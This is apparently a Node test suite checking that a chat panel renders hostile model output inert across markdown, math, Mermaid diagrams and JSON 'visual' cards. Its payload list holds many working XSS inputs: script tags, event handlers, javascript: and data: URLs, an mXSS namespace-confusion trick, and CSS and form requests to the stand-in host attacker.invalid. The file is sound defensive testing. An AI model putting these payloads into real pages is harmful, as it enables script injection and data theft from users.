const { test } = require("node:test");
const assert = require("node:assert/strict");
const { openPanel } = require("./harness.cjs");
const { installTools } = require("./render-util.cjs");

const mermaid = source => "```mermaid\n" + source + "\n```";

// Every payload below tries to run script, fire a handler, load a remote resource or leave a dangerous element in the
// answer. Payload code reports through window.__xss; remote loads go to attacker.invalid, which the page would request
// if anything let it through. Mermaid and KaTeX payloads join this list with their renderers.
const PAYLOADS = [
  ["script tag", "<script>window.__xss.push('script')</script>\n\nafter"],
  ["script tag inside a paragraph", "text <script>window.__xss.push('inline')</script> more"],
  ["img onerror", "<img src=x onerror=\"window.__xss.push('img')\">"],
  ["inline img with a remote source and handler", 'text <img src="https://attacker.invalid/p.png" onerror="window.__xss.push(\'img2\')"> more'],
  ["markdown image to a remote host", "![x](https://attacker.invalid/pixel.png)"],
  ["onclick on a link", '<a href="https://example.test" onclick="window.__xss.push(\'click\')">x</a>'],
  ["onmouseover on a paragraph", '<p onmouseover="window.__xss.push(\'hover\')">hover me</p>'],
  ["ontoggle on details", '<details open ontoggle="window.__xss.push(\'toggle\')"><summary>s</summary>b</details>'],
  ["javascript link in markdown", "[x](javascript:window.__xss.push('js'))"],
  ["javascript link in html", '<a href="javascript:window.__xss.push(\'js\')">x</a>'],
  ["javascript link with entity obfuscation", '<a href="jav&#x61;script:window.__xss.push(\'js\')">x</a>'],
  ["data link in markdown", "[x](data:text/html;base64,PHNjcmlwdD53aW5kb3cuX194c3MucHVzaCgnZCcpPC9zY3JpcHQ+)"],
  ["data link in html", '<a href="data:text/html,<script>window.__xss.push(1)</script>">x</a>'],
  ["vbscript link", "[x](vbscript:msgbox(1))"],
  ["svg onload", '<svg onload="window.__xss.push(\'svg\')"></svg>'],
  ["svg script", "<svg><script>window.__xss.push('svgscript')</script></svg>"],
  ["svg use with a data reference", '<svg><use href="data:image/svg+xml,<svg id=x xmlns=http://www.w3.org/2000/svg onload=window.__xss.push(1)/>#x"/></svg>'],
  ["svg animate handler", '<svg><animate onbegin="window.__xss.push(\'anim\')" attributeName="x"/></svg>'],
  ["mathml namespace confusion", '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img&Tab;src=1&Tab;onerror=window.__xss.push(&apos;mxss&apos;)&gt;">'],
  ["iframe javascript url", '<iframe src="javascript:window.__xss.push(\'frame\')"></iframe>'],
  ["iframe srcdoc", '<iframe srcdoc="<script>parent.__xss.push(1)</script>"></iframe>'],
  ["object and embed", '<object data="javascript:window.__xss.push(1)"></object><embed src="javascript:window.__xss.push(1)">'],
  ["form with autofocus input", '<form action="https://attacker.invalid/collect"><input name="q" autofocus onfocus="window.__xss.push(1)"><button formaction="https://attacker.invalid/">go</button></form>'],
  ["style import", "<style>@import url(https://attacker.invalid/x.css);</style>"],
  ["stylesheet link", '<link rel="stylesheet" href="https://attacker.invalid/x.css">'],
  ["inline style that loads a remote image", '<p style="background:url(https://attacker.invalid/bg.png)">x</p>'],
  ["meta refresh", '<meta http-equiv="refresh" content="0;url=https://attacker.invalid/">'],
  ["base href", '<base href="https://attacker.invalid/"><a href="/x">x</a>'],
  ["raw html in a table cell", "| a | b |\n|---|---|\n| <img src=x onerror=\"window.__xss.push('cell')\"> | <script>window.__xss.push('cell2')</script> |"],
  ["html inside a code fence", "```html\n<script>window.__xss.push('fence')</script>\n<img src=x onerror=\"window.__xss.push('fence2')\">\n```"],
  ["html inside inline code", "`<img src=x onerror=window.__xss.push(1)>`"],
  ["noscript and template", '<noscript><p title="</noscript><img src=x onerror=window.__xss.push(1)>"></noscript><template><script>window.__xss.push(1)</script></template>'],
  ["unfinished tag at the end of a stream", "text <img src=x onerror=window.__xss.push(1)"],
  ["entity-encoded handler name", '<p on&#x63;lick="window.__xss.push(1)">x</p>'],
  ["heading with a handler", '<h1 onclick="window.__xss.push(1)">x</h1>\n==='],
  ["math href with a javascript url", "$\\href{javascript:window.__xss.push('href')}{x}$"],
  ["math url with a javascript url", "$\\url{javascript:window.__xss.push('url')}$"],
  ["math href to a web page", "$\\href{https://example.test}{x}$"],
  ["math includegraphics from a remote host", "$\\includegraphics{https://attacker.invalid/x.png}$"],
  ["math htmlClass", "$\\htmlClass{x}{y}$"],
  ["math htmlStyle that loads a remote image", "$\\htmlStyle{background:url(https://attacker.invalid/s)}{y}$"],
  ["math htmlData", "$\\htmlData{a=b}{y}$"],
  ["math color that loads a remote image", "$\\textcolor{url(https://attacker.invalid/c)}{x}$"],
  ["math text holding an img tag", "$\\text{<img src=x onerror=window.__xss.push(1)>}$"],
  ["display math closing a span early", "$$\\text{</span><img src=x onerror=window.__xss.push(1)>}$$"],
  ["mermaid click callback", mermaid('flowchart TD\n    A[Click me] --> B\n    click A call window.__xss.push("callback")()\n    click B call callback()')],
  ["mermaid click to a javascript url", mermaid('flowchart TD\n    A[Click me] --> B\n    click A href "javascript:window.__xss.push(\'href\')" _blank\n    click B "javascript:window.__xss.push(\'plain\')" "tooltip"')],
  ["mermaid directive that loosens the security level", mermaid('%%{init: {"securityLevel": "loose"}}%%\nflowchart TD\n    A[Click me] --> B\n    click A href "javascript:window.__xss.push(\'loose\')"')],
  ["mermaid label holding an img tag", mermaid('flowchart TD\n    A["<img src=x onerror=window.__xss.push(\'label\')>"] --> B')],
  ["mermaid label holding a script tag", mermaid('flowchart TD\n    A["<script>window.__xss.push(\'label\')</script>"] --> B["<svg onload=window.__xss.push(1)>"]')],
  ["mermaid directive that turns html labels on", mermaid('%%{init: {"flowchart": {"htmlLabels": true}, "htmlLabels": true}}%%\nflowchart TD\n    A["<img src=x onerror=window.__xss.push(\'html\')>"] --> B')],
  ["mermaid theme css that loads a remote image", mermaid('%%{init: {"themeCSS": ".node rect { fill: url(https://attacker.invalid/x) }"}}%%\nflowchart TD\n    A --> B')],
  ["mermaid class definition with a remote fill", mermaid('flowchart TD\n    A --> B\n    classDef bad fill:url(https://attacker.invalid/f),stroke:#000\n    class A bad')],
  ["mermaid node style with a remote fill", mermaid('flowchart TD\n    A --> B\n    style A fill:url(https://attacker.invalid/s)')],
  ["mermaid link style with a remote stroke", mermaid('flowchart TD\n    A --> B\n    linkStyle 0 stroke:url(https://attacker.invalid/l)')],
  ["mermaid font family that carries a rule", mermaid('%%{init: {"fontFamily": "x;background:url(https://attacker.invalid/ff)"}}%%\nflowchart TD\n    A --> B')],
  ["mermaid node with a remote image", mermaid('flowchart TD\n    A@{ img: "https://attacker.invalid/i.png", label: "x", pos: "b", w: 60, h: 60, constraint: "on" } --> B')],
  ["mermaid style rule that hides url( behind css escapes", mermaid("flowchart TD\n    A --> B\n    style A fill:\\75 rl(https://attacker.invalid/esc),stroke:#000\n    classDef bad background:\\75\\72\\6C(https://attacker.invalid/esc2)\n    class B bad")],
  ["mermaid frontmatter config with theme css", mermaid('---\nconfig:\n  themeCSS: ".node rect { fill: url(https://attacker.invalid/fm) }"\n---\nflowchart TD\n    A --> B')],
  ["mermaid style rule on the same line as a statement", mermaid("flowchart TD\n    A --> B; style A fill:URL ( https://attacker.invalid/semi )")],
  ["mermaid sequence message holding an img tag", mermaid("sequenceDiagram\n    Alice->>Bob: <img src=x onerror=window.__xss.push('seq')>")],
  ["mermaid mindmap node holding html", mermaid("mindmap\n  root\n    <img src=x onerror=window.__xss.push('mm')>")],
  ["visual card holding markup in its strings", "```visual\n" + JSON.stringify({ title: "<img src=x onerror=window.__xss.push('vt')>", blocks: [{ type: "stats", items: [{ label: "<svg onload=window.__xss.push(1)>", value: "<script>window.__xss.push(2)</script>" }] },
    { type: "list", items: [{ title: "<a href='javascript:window.__xss.push(3)'>x</a>", text: "<style>@import url(https://attacker.invalid/v.css)</style>", icon: "x\"); background: url(https://attacker.invalid/i" }] }] }) + "\n```"],
  ["visual card with url and style values", "```visual\n" + JSON.stringify({ blocks: [{ type: "bars", max: "1; background:url(https://attacker.invalid/m)", items: [{ label: "javascript:window.__xss.push(4)", value: "url(https://attacker.invalid/v) 50%", tone: "good;background:url(https://attacker.invalid/t)" }] },
    { type: "header", title: "data:text/html,<script>window.__xss.push(5)</script>", badge: "<img src=x onerror=window.__xss.push(6)>", icon: "https://attacker.invalid/icon.svg" }] }) + "\n```"],
  ["visual fence that is not a card", "```visual\n<img src=x onerror=window.__xss.push('vf')> {\"blocks\": [{\"type\": \"<script>\"}]}\n```"],
];

test("hostile model output renders inert", async t => {
  const page = await openPanel(t);
  await page.evaluate(installTools);
  const remote = [], dialogs = [];
  page.on("request", r => { if (r.url().includes("attacker.invalid")) remote.push(r.url()); });
  page.on("dialog", d => { dialogs.push(d.message()); d.dismiss(); });
  const url = page.url();
  for (const [name, markdown] of PAYLOADS) {
    await t.test(name, async () => {
      const findings = await page.evaluate(async md => {
        window.__xss = [];
        const el = mount(md);
        await settle();
        await new Promise(r => setTimeout(r, 120));
        const forbidden = new Set(["script", "iframe", "frame", "frameset", "object", "embed", "applet", "img", "video", "audio", "source", "track", "link", "meta", "base", "form", "textarea", "select", "option", "noscript", "template", "slot", "style", "use", "image", "animate", "set", "foreignobject"]);
        const found = [];
        // a url that is not a fragment reference leaves the document; fragment references (url(#marker)) stay inside it
        const outside = /url\(\s*(?!["']?#)|expression\(|@import|behavior\s*:/i;
        for (const node of el.querySelectorAll("*")) {
          const tag = node.localName, inDiagram = !!node.closest(".diagram"), inMath = !!node.closest(".math");
          // Mermaid draws with a style element and KaTeX positions boxes with inline styles; they get the url check, nothing else does
          if ((forbidden.has(tag) && !(tag === "style" && inDiagram)) || (tag === "input" && node.type !== "checkbox")) found.push("element " + tag);
          if (inDiagram && tag === "a") found.push("link inside a diagram");
          if (tag === "style" && outside.test(node.textContent)) found.push("style rule that reaches outside the document");
          for (const { name, value } of node.attributes) {
            if (/^on/i.test(name)) found.push(`handler ${tag}[${name}]`);
            if (name === "style" && !inMath && !inDiagram) found.push(`style attribute on ${tag}`);
            if (/^(style|fill|stroke|filter|clip-path|mask|marker-start|marker-mid|marker-end|cursor|background|href|xlink:href|src)$/i.test(name) && outside.test(value)) found.push(`remote reference in ${tag}[${name}]`);
            if (/^(src|srcdoc|xlink:href|action|formaction|data|poster|background|ping)$/i.test(name)) found.push(`url attribute ${tag}[${name}]`);
            if (name === "href" && !/^https?:\/\//i.test(value) && !(inDiagram && value.startsWith("#"))) found.push(`href ${value.slice(0, 40)}`);
          }
        }
        if (el.querySelector(".math a")) found.push("anchor inside math");
        return { executed: window.__xss, found, text: el.textContent };
      }, markdown);
      assert.deepEqual(findings.executed, [], "script ran");
      assert.deepEqual(findings.found, []);
      if (name.startsWith("html inside")) assert.match(findings.text, /<(script|img)/, "the payload stays visible as text");
    });
  }
  assert.deepEqual(remote, [], "nothing requested attacker.invalid");
  assert.deepEqual(dialogs, []);
  assert.equal(page.url(), url, "the panel did not navigate");
});

test("every http link opens in a new tab without a referrer or opener", async t => {
  const page = await openPanel(t);
  await page.evaluate(installTools);
  const attrs = await page.evaluate(() => [...mount('[a](https://example.test/a) <a href="https://example.test/b" target="_self" rel="opener">b</a>').querySelectorAll("a")].map(a => [a.target, a.rel]));
  assert.deepEqual(attrs, [["_blank", "noopener noreferrer"], ["_blank", "noopener noreferrer"]]);
});
